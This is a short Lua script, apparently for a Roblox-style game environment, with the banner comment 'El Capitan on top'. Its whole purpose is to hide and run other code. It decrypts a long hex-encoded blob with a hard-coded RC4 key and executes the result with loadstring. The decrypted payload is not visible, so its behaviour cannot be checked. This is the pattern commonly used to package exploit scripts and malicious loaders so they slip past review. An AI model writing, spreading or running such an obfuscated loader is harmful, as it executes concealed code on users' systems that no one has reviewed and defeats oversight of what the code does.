--[[ ⚓ El Capitan on top ]]
local k="fa5013dcae1f2e00fb12ebf9dc546bef1de39fc62466d555dc8494be3f200b24"
local d="035e2dbf9fa6ee992b457a5f6c74d9b2663926d791dacda56d7e80adee5c39f9ff0170850e72eee3858116371354f74995a86764bd97ec73a9ec7fa52423058be7dd5f352e7ffc066514e42b625b4a2b0a473ad1fc8bb336915da576418da2a72adc105c11b03cbc21bb24af09dd43f18a56fdb28d5f7c720a58e62292fcfbc2d7a8630bd7d2bf3f075d25c4ae24c0cdbd1817858fd00e5fc52d915554b0ceea35a85ac782d428cea75082973927fbac92bdb8bde7880bcdb7e23301e1d644c02f71f1d64a04394f143782466d7790f12d25dd9bf3dde7b03a606220d8673ed513e71ccdc5767a86d9dab7b23f3b4b94d6c71bdc7cd918e1f9f06945f5252667e63d6152a096fa947e86a1b6cfaa5dff83bacecd0d5fdf61e6c3e0dc5c9fcf641f2b45a74fd39842a94c568cfb3d38304afa25a681731e40b9e3df208bd748a112386010d5c18a433fb18f2ca5458a03dae4de38cfa16efc5fb319a0e9c2b4a990921b88ed3ef83934be143f6d579634da6ae5b16af1396f8b5f3a997870d78ad9417c1218dc533391bdce61de3bf5bc6d46b54ac768f9e2ea2089be333c7a1a59b7102c7f0183180b892f3e662193583dd4be95bea9daaae6f6c845888f0ea51f"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
